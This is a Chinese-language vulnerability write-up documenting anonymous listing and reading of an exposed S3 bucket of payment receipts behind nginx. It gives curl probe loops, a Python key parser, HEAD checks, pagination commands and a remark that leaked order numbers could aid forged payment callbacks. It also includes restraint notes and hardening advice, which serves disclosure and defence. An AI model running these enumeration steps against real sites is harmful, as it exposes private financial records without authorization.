# 收款面对象存储桶：S3 ListBucketResult 未认证匿名列举（可复现）

## 0. 结论
目标站点前置 nginx 将对象存储桶目录反代到公网，且桶 ACL 允许匿名 ListBucket：
零凭据一次 GET 即返回合法 `<ListBucketResult>` XML，单页 1000 个对象 Key，`IsTruncated=true` 可翻页；
列出的对象同样可匿名读取（HEAD 200）。桶内是收款侧支付凭证（订单号命名 PDF 788 个 + PNG 148 个）。

与已知阴性样本的区别：**必须看到 XML 里的 `<Key>`**，只看到「200 + HTML 首页」属于 SPA/nginx 回落，不能算列举成功。

## 1. 前置条件
- 目标站点 443 可达；无需任何账号 / token / Cookie / Authorization。
- 候选前缀来源：支付网关/收银台下发的收款 URL、页面静态资源 src、JS bundle 里的桶名常量。
- 已验证形态：`/<bucket名>/`（如 `/zj-prod-pay/`）与 `/pay/` 同桶两别名（响应逐字节相同）。

## 2. 匿名列举（主判据）

```bash
T=https://<TARGET_HOST>
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'

# 探测多个候选前缀
for p in "/zj-prod-pay/" "/pay/" "/oss/" "/static/"; do
  code=$(curl -sS -m 25 -H "User-Agent: $UA" -o "body_$(echo $p | tr -d '/').bin" \
        -w '%{http_code} %{size_download} %{content_type}' "$T$p")
  echo "$p -> $code"
done
```

命中判据（四条同时成立）：

| # | 判据 | 说明 |
|---|------|------|
| a | HTTP 200 | 必须再看响应体类型 |
| b | Content-Type 含 `xml` | `application/xml; charset=UTF-8` 常见 |
| c | 正文以 `<?xml` 开头且含 `<ListBucketResult` + `<Name>xxx</Name>` | 桶名会直接回显 |
| d | 含 `<Contents><Key>...</Key>`，并带 `<IsTruncated>` | 一条 `<Key>` 就是一个可读对象地址 |

原始响应头样例（已脱敏为结构性描述）：

```
HTTP/1.1 200 OK
Content-Type: application/xml; charset=UTF-8
Content-Length: 282501
Server: nginx
Access-Control-Allow-Origin: *
```

正文样例（截断）：

```xml
<?xml version='1.0' encoding='UTF-8'?>
<ListBucketResult xmlns='http://doc.s3.amazonaws.com/2006-03-01'>
  <Name>zj-prod-pay</Name><Prefix></Prefix><Marker></Marker>
  <NextMarker>2024-04-11/PDF/2024041100085000512513121616610047099089.pdf</NextMarker>
  <IsTruncated>true</IsTruncated>
  <Contents><Key>2024-04-11/PDF/2024041100085000512513121616610047099089.pdf</Key><Size>214180</Size>...</Contents>
  ... 共 1000 条 Contents ...
</ListBucketResult>
```

## 3. 解析清单：看资产价值

```python
import re
from collections import Counter

x = open('body.bin','rb').read().decode('utf-8','ignore')
print('bucket =', re.search(r'<Name>(.*?)</Name>', x).group(1))
keys = re.findall(r'<Key>(.*?)</Key>', x)
sizes = [int(s) for s in re.findall(r'<Size>(\d+)</Size>', x)]
print('objects =', len(keys), '| total_MB =', round(sum(sizes)/1048576, 2))
print('truncated =', re.search(r'<IsTruncated>(\w+)</IsTruncated>', x).group(1))
print('next marker =', (re.search(r'<NextMarker>(.*?)</NextMarker>', x) or [None,''])[1])
ext = Counter(k.rsplit('.',1)[-1] if '.' in k.split('/')[-1] else '(none)' for k in keys)
print('ext =', ext.most_common())
print('top dirs =', Counter(k.split('/')[0] for k in keys).most_common(5))
```

判读要点：
- `pdf/png` 占比高 ⇒ 多半是支付凭证/回单/收款截图；
- Key 内含 20 位左右数字串 ⇒ 订单号，可与充值回调/提现单据交叉核对；
- `html/js` ⇒ 可能连带泄露前端源码或后台静态页；
- 日期分层目录 ⇒ 营业时间跨度，可用于界定影响面。

## 4. 证明对象匿名可读（只 HEAD，不批量下载）

```bash
curl -sS -m 20 -I "$T/zj-prod-pay/2024-04-11/PDF/2024041100085000512513121616610047099089.pdf"
```

期望：

```
HTTP/1.1 200 OK
Content-Length: 214180          # 与列表 <Size> 一致
Content-Type: application/octet-stream
Etag: "e672a446849ca6156ab4bb5b29a1f1c5"
```

## 5. 同桶多前缀归并 + 阴性对照（必做）

```bash
# 别名前缀：响应逐字节相同 ⇒ 同一桶，报告里只算一条
curl -sS -o b1.bin "$T/zj-prod-pay/"
curl -sS -o b2.bin "$T/pay/"
md5sum b1.bin b2.bin

# 阴性对照：根路径/随机路径应与桶响应明显不同（本例 404 / 555B nginx 兜底页）
curl -sS -o /dev/null -w '%{http_code} %{size_download}\n' "$T/"
curl -sS -o /dev/null -w '%{http_code} %{size_download}\n' "$T/zz-no-such-path-i23823/"
```

没有对照，就无法排除「站点所有路径都 200」的兜底型误报。

## 6. 翻页（按需克制）

```bash
# S3 v1 marker
curl -sS -H "User-Agent: $UA" "$T/zj-prod-pay/?marker=<URL编码的NextMarker>"
# S3 v2（若支持）
curl -sS -H "User-Agent: $UA" "$T/zj-prod-pay/?list-type=2&continuation-token=<token>"
```

验证「可翻页」翻 1–2 页即可，**不要批量下载凭证**——影响面用「单页条数 × 目录跨度」估算即可，避免越界。

## 7. 失败时的常见原因

| 现象 | 判定 | 下一步 |
|------|------|--------|
| 200 但是 HTML 首页/SPA，无 `ListBucketResult` | 路由回落，**不是**列举成功 | 换前缀；或按 kb#293 的方法判「桶不可列举」 |
| 403 + `AccessDenied` / `AccessControlListNotSupported`，错误体点名桶 | 桶存在、ListBucket 私有 | 继续测 GetObject 是否放行（kb#504 判定矩阵） |
| 404 + nginx 默认页 | 前缀不存在 | 从网关下发 URL / JS 常量重新取前缀 |
| 200 返回 `autoindex` 目录 HTML | 是 Web 目录列表，不是 S3 | 按目录列表问题单独记录，别混用结论 |
| 结果随出口 IP 变化 | 代理/边缘改写了回包 | `--noproxy '*'` 或固定 UA 重测一次 |

## 8. 影响与延伸
- 直接泄露：收款侧凭证对象清单（订单号、金额回单、收款截图）与对象本体；可据此还原收款节奏与渠道。
- 链路延伸：订单号可作为充值回调伪造/补单核对的「合法单据池」，但**回调伪造仍需另证**（签名、幂等、订单状态机），本条目只证明列举与读取。
- 加固视角：桶 ACL 应为 private，仅通过带签名 URL / 后端代理下发；nginx 不得把桶根路径直接反代到公网。